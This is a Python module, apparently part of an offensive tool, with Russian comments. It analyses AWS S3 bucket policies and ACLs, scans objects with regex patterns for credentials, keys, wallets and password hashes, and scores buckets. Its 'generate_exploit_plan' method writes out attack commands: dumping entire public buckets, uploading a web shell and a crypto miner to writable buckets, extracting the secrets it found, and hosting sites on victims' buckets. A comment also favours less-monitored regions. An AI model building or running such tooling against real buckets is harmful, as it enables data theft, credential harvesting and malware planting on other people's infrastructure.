"""
CORE S3 ANALYTICS ENGINE
- IAM Policy Analysis
- ACL Decoding
- Auto-Exploit
- Scoring System
"""

import json
import re
import boto3
from botocore.config import Config
from botocore.exceptions import ClientError, NoCredentialsError
import requests
from urllib.parse import urlparse
import base64
import hashlib
import threading
from typing import Dict, List, Any, Optional
import yaml
import sqlite3
from datetime import datetime

class S3Analytics:
    def __init__(self):
        self.findings = []
        self.secrets_found = []
        self.critical_files = [
            '.env', '.aws/credentials', 'config.json', 
            'wp-config.php', 'database.yml', 'settings.py',
            'private.key', 'id_rsa', 'config.php',
            'secrets.json', 'credentials.json', 'firebase.json'
        ]
        
    def analyze_bucket_policy(self, policy_json: str) -> Dict:
        """Анализ политики бакета"""
        analysis = {
            'public': False,
            'vulnerable_statements': [],
            'wildcards': [],
            'risks': []
        }
        
        try:
            policy = json.loads(policy_json) if isinstance(policy_json, str) else policy_json
            
            for statement in policy.get('Statement', []):
                # Проверяем публичный доступ
                if statement.get('Principal') == '*':
                    analysis['public'] = True
                    analysis['risks'].append('PUBLIC_ACCESS_ALLOWED')
                
                # Проверяем опасные действия
                actions = statement.get('Action', [])
                if isinstance(actions, str):
                    actions = [actions]
                
                dangerous_actions = ['s3:*', 's3:Put*', 's3:Delete*', 's3:GetObject*']
                for action in actions:
                    if any(da in action for da in dangerous_actions):
                        analysis['vulnerable_statements'].append({
                            'action': action,
                            'principal': statement.get('Principal', {})
                        })
                
                # Ищем wildcards в ресурсах
                resources = statement.get('Resource', [])
                if isinstance(resources, str):
                    resources = [resources]
                
                for resource in resources:
                    if '*' in resource:
                        analysis['wildcards'].append(resource)
                        analysis['risks'].append('WILDCARD_IN_RESOURCE')
                        
        except Exception as e:
            analysis['error'] = str(e)
            
        return analysis
    
    def decode_acl(self, acl_data: Dict) -> Dict:
        """Декодирование ACL"""
        acl_analysis = {
            'public_read': False,
            'public_write': False,
            'authenticated_users_read': False,
            'owner_permissions': {},
            'grants': []
        }
        
        for grant in acl_data.get('Grants', []):
            grantee = grant.get('Grantee', {})
            permission = grant.get('Permission', '')
            
            # URI для публичного доступа
            if 'URI' in grantee:
                uri = grantee['URI']
                if 'AllUsers' in uri:
                    if permission in ['READ', 'FULL_CONTROL']:
                        acl_analysis['public_read'] = True
                    if permission in ['WRITE', 'FULL_CONTROL']:
                        acl_analysis['public_write'] = True
                elif 'AuthenticatedUsers' in uri:
                    acl_analysis['authenticated_users_read'] = True
            
            # Канонический ID владельца
            if 'ID' in grantee:
                acl_analysis['owner_permissions'] = {
                    'id': grantee['ID'],
                    'permission': permission
                }
            
            acl_analysis['grants'].append({
                'grantee': grantee,
                'permission': permission
            })
            
        return acl_analysis
    
    def check_object_sensitivity(self, key: str, content: str = None) -> Dict:
        """Проверка объекта на чувствительные данные"""
        score = 0
        patterns = []
        data_type = "unknown"
        
        # Паттерны для секретов
        secret_patterns = {
            'AWS_ACCESS_KEY': r'AKIA[0-9A-Z]{16}',
            'AWS_SECRET_KEY': r'[0-9a-zA-Z/+]{40}',
            'PRIVATE_KEY': r'-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----',
            'JWT_TOKEN': r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}',
            'DATABASE_URL': r'(mysql|postgresql|mongodb)://[^:\s]+:[^@\s]+@[^/\s]+/[^\s]+',
            'API_KEY': r'(api[_-]?key|secret[_-]?key)[=:\s]+["\']?[A-Za-z0-9_-]{20,}["\']?',
            'CRYPTO_WALLET': r'[13][a-km-zA-HJ-NP-Z1-9]{25,34}|0x[a-fA-F0-9]{40}',
            'MNEMONIC': r'(\b\w+\b\s){11,23}\b\w+\b',
            'HASH_MD5': r'\b[a-fA-F0-9]{32}\b',
            'HASH_SHA1': r'\b[a-fA-F0-9]{40}\b',
            'HASH_SHA256': r'\b[a-fA-F0-9]{64}\b',
            'HASH_SHA512': r'\b[a-fA-F0-9]{128}\b',
            'HASH_BCRYPT': r'\$2[ayb]\$.{56}',
            'HASH_SALTED_MD5': r'\b[a-fA-F0-9]{32}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'HASH_SALTED_SHA1': r'\b[a-fA-F0-9]{40}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'HASH_SALTED_SHA256': r'\b[a-fA-F0-9]{64}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'HASH_SALTED_SHA512': r'\b[a-fA-F0-9]{128}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'HASH_SALTED_MD5_REV': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{32}\b',
            'HASH_SALTED_SHA1_REV': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{40}\b',
            'HASH_SALTED_SHA256_REV': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{64}\b',
            'HASH_SALTED_SHA512_REV': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{128}\b'
        }
        
        # Проверяем имя файла
        key_lower = key.lower()
        for critical in self.critical_files:
            if critical in key_lower:
                score += 50
                patterns.append(f'CRITICAL_FILE: {critical}')
                data_type = "config"
                break
        
        # Проверяем расширения
        if key_lower.endswith(('.pem', '.key', '.ppk')):
            score += 40
            data_type = "private_key"
        elif key_lower.endswith(('.sql', '.bak', '.backup')):
            score += 30
            data_type = "database_dump"
        elif key_lower.endswith(('.log', '.txt')):
            score += 5
            data_type = "log"
        
        # Если есть контент, проверяем паттерны
        if content:
            for name, pattern in secret_patterns.items():
                matches = re.findall(pattern, content, re.IGNORECASE)
                if matches:
                    score += 30
                    patterns.append(f'{name}_FOUND')
                    data_type = "secret"
                    
                    # Сохраняем найденные секреты
                    self.secrets_found.append({
                        'key': key,
                        'type': name,
                        'matches': matches[:3],  # Первые 3 совпадения
                        'score': score
                    })
        
        # Определяем уровень угрозы
        if score >= 70:
            threat_level = "CRITICAL"
        elif score >= 40:
            threat_level = "HIGH"
        elif score >= 20:
            threat_level = "MEDIUM"
        else:
            threat_level = "LOW"
        
        return {
            'score': score,
            'threat_level': threat_level,
            'patterns_found': patterns,
            'data_type': data_type
        }
    
    def generate_exploit_plan(self, bucket_info: Dict) -> List[Dict]:
        """Генерация плана эксплойта на основе найденных уязвимостей"""
        exploits = []
        
        # Если публичный READ
        if bucket_info.get('public_read'):
            exploits.append({
                'type': 'DATA_EXFILTRATION',
                'description': 'Публичный доступ на чтение',
                'commands': [
                    f"# Скачать все объекты\naws s3 sync s3://{bucket_info['name']} ./dump/",
                    f"# Листинг объектов\naws s3 ls s3://{bucket_info['name']} --recursive"
                ],
                'risk': 'HIGH'
            })
        
        # Если публичный WRITE
        if bucket_info.get('public_write'):
            exploits.append({
                'type': 'UPLOAD_MALICIOUS',
                'description': 'Публичный доступ на запись',
                'commands': [
                    f"# Загрузить web-shell\naws s3 cp shell.php s3://{bucket_info['name']}/",
                    f"# Загрузить майнер\naws s3 cp miner.sh s3://{bucket_info['name']}/"
                ],
                'risk': 'CRITICAL'
            })
        
        # Если найдены секреты
        if bucket_info.get('secrets_found'):
            exploits.append({
                'type': 'SECRETS_EXTRACTION',
                'description': 'Найдены секреты в файлах',
                'commands': [
                    "# Автоматическое извлечение:\npython3 extract_secrets.py --bucket " + bucket_info['name'],
                    "# Ручная проверка найденных файлов"
                ],
                'risk': 'CRITICAL'
            })
        
        # Проверка на возможность поднятия сервера
        if any(f.endswith(('.html', '.js', '.css', '.php')) for f in bucket_info.get('files', [])):
            exploits.append({
                'type': 'HOST_WEBSITE',
                'description': 'Можно поднять веб-сайт',
                'commands': [
                    f"# Включить статический хостинг\naws s3 website s3://{bucket_info['name']} --index-document index.html",
                    f"# URL сайта: http://{bucket_info['name']}.s3-website-{bucket_info.get('region', 'us-east-1')}.amazonaws.com"
                ],
                'risk': 'MEDIUM'
            })
        
        return exploits
    
    def calculate_bucket_score(self, bucket_info: Dict) -> Dict:
        """Расчет скоринга для бакета"""
        score = 0
        factors = []
        
        # Публичный доступ
        if bucket_info.get('public_read'):
            score += 40
            factors.append('PUBLIC_READ_ACCESS')
        if bucket_info.get('public_write'):
            score += 60
            factors.append('PUBLIC_WRITE_ACCESS')
        
        # Количество объектов
        object_count = bucket_info.get('object_count', 0)
        if object_count > 1000:
            score += 20
            factors.append('LARGE_BUCKET')
        
        # Наличие секретов
        if bucket_info.get('secrets_found'):
            score += 50
            factors.append('SECRETS_PRESENT')
        
        # Чувствительные файлы
        sensitive_files = bucket_info.get('sensitive_files', [])
        if sensitive_files:
            score += len(sensitive_files) * 10
            factors.append(f'SENSITIVE_FILES_{len(sensitive_files)}')
        
        # Регион (некоторые регионы менее мониторятся)
        risky_regions = ['cn-', 'us-gov-', 'ap-']
        region = bucket_info.get('region', '')
        if any(risky in region for risky in risky_regions):
            score += 15
            factors.append('RISKY_REGION')
        
        # Уровень угрозы
        if score >= 80:
            threat = "CRITICAL"
            color = "#FF0000"
        elif score >= 60:
            threat = "HIGH"
            color = "#FF6B00"
        elif score >= 40:
            threat = "MEDIUM"
            color = "#FFD700"
        else:
            threat = "LOW"
            color = "#00FF00"
        
        return {
            'total_score': score,
            'threat_level': threat,
            'color': color,
            'factors': factors,
            'recommendation': self.get_recommendation(threat)
        }
    
    def get_recommendation(self, threat_level: str) -> str:
        """Рекомендации по уровню угрозы"""
        recommendations = {
            'CRITICAL': 'НЕМЕДЛЕННОЕ ВМЕШАТЕЛЬСТВО! Бакет полностью открыт с секретами',
            'HIGH': 'Срочное исправление. Опасные настройки доступа',
            'MEDIUM': 'Требуется аудит. Возможны проблемы',
            'LOW': 'Мониторинг. Минимальные риски'
        }
        return recommendations.get(threat_level, 'Неизвестный уровень угрозы')
